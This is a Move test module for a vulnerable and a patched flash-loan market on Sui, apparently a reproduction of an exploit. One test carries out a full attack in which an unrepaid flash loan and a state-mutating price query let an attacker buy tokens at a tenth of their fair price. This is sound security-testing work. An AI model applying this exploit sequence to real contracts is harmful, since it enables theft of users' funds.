#[test_only]
module nemo_flash_query::nemo_tests;

use nemo_flash_query::market_fixed;
use nemo_flash_query::market_vulnerable;
use sui::coin;
use sui::test_scenario as ts;

const ADMIN: address = @0xA;
const ATTACKER: address = @0xBAD;

// Pool: 1,000,000 SY and 1,000,000 PY (index 1.0), shared by ADMIN.

fun setup_vulnerable(): ts::Scenario {
    let mut sc = ts::begin(ADMIN);
    market_vulnerable::create(
        coin::mint_for_testing<market_vulnerable::SY>(1_000_000, ts::ctx(&mut sc)),
        coin::mint_for_testing<market_vulnerable::PY>(1_000_000, ts::ctx(&mut sc)),
        ts::ctx(&mut sc),
    );
    ts::next_tx(&mut sc, ATTACKER);
    sc
}

fun setup_fixed(): ts::Scenario {
    let mut sc = ts::begin(ADMIN);
    market_fixed::create(
        coin::mint_for_testing<market_fixed::SY>(1_000_000, ts::ctx(&mut sc)),
        coin::mint_for_testing<market_fixed::PY>(1_000_000, ts::ctx(&mut sc)),
        ts::ctx(&mut sc),
    );
    ts::next_tx(&mut sc, ATTACKER);
    sc
}

// Full attack in one transaction by an unprivileged address.
#[test]
fun vulnerable_attack_drains_and_buys_at_manipulated_price() {
    let mut sc = setup_vulnerable();
    let mut m = ts::take_shared<market_vulnerable::Market>(&sc);

    assert!(market_vulnerable::get_sy_amount_in_for_exact_py_out(&mut m, 100_000) == 100_000);

    let mut loan = market_vulnerable::flash_loan(&mut m, 900_000, ts::ctx(&mut sc));
    let cost = market_vulnerable::get_sy_amount_in_for_exact_py_out(&mut m, 100_000);
    assert!(cost == 10_000); // 10x below the fair price
    let payment = loan.split(cost, ts::ctx(&mut sc));
    let py = market_vulnerable::swap_sy_for_exact_py(&mut m, payment, 100_000, ts::ctx(&mut sc));

    assert!(py.value() == 100_000);
    assert!(loan.value() == 890_000); // never repaid
    assert!(market_vulnerable::sy_reserve(&m) == 110_000);

    transfer::public_transfer(loan, ATTACKER);
    transfer::public_transfer(py, ATTACKER);
    ts::return_shared(m);
    ts::end(sc);
}

#[test]
fun vulnerable_query_mutates_state() {
    let mut sc = setup_vulnerable();
    let mut m = ts::take_shared<market_vulnerable::Market>(&sc);
    let before = market_vulnerable::py_index(&m);
    let loan = market_vulnerable::flash_loan(&mut m, 900_000, ts::ctx(&mut sc));
    let _ = market_vulnerable::get_sy_amount_in_for_exact_py_out(&mut m, 1);
    assert!(market_vulnerable::py_index(&m) != before);
    transfer::public_transfer(loan, ATTACKER);
    ts::return_shared(m);
    ts::end(sc);
}

#[test]
fun fixed_flash_loan_round_trip_with_fee() {
    let mut sc = setup_fixed();
    let mut m = ts::take_shared<market_fixed::Market>(&sc);
    let (mut loan, receipt) = market_fixed::flash_loan(&mut m, 900_000, ts::ctx(&mut sc));
    loan.join(coin::mint_for_testing<market_fixed::SY>(450, ts::ctx(&mut sc)));
    market_fixed::repay(&mut m, loan, receipt);
    assert!(market_fixed::sy_reserve(&m) == 1_000_450);
    ts::return_shared(m);
    ts::end(sc);
}

#[test]
#[expected_failure(abort_code = 1, location = nemo_flash_query::market_fixed)]
fun fixed_flash_loan_rejects_short_repayment() {
    let mut sc = setup_fixed();
    let mut m = ts::take_shared<market_fixed::Market>(&sc);
    let (loan, receipt) = market_fixed::flash_loan(&mut m, 900_000, ts::ctx(&mut sc));
    market_fixed::repay(&mut m, loan, receipt);
    ts::return_shared(m);
    ts::end(sc);
}

// While the loan is out the patched query prices from live reserves, but nothing is
// cached, and the loan must be repaid before the transaction can finish.
#[test]
fun fixed_query_is_read_only() {
    let mut sc = setup_fixed();
    let m = ts::take_shared<market_fixed::Market>(&sc);
    assert!(market_fixed::get_sy_amount_in_for_exact_py_out(&m, 100_000) == 100_000);
    assert!(market_fixed::get_sy_amount_in_for_exact_py_out(&m, 100_000) == 100_000);
    ts::return_shared(m);
    ts::end(sc);
}
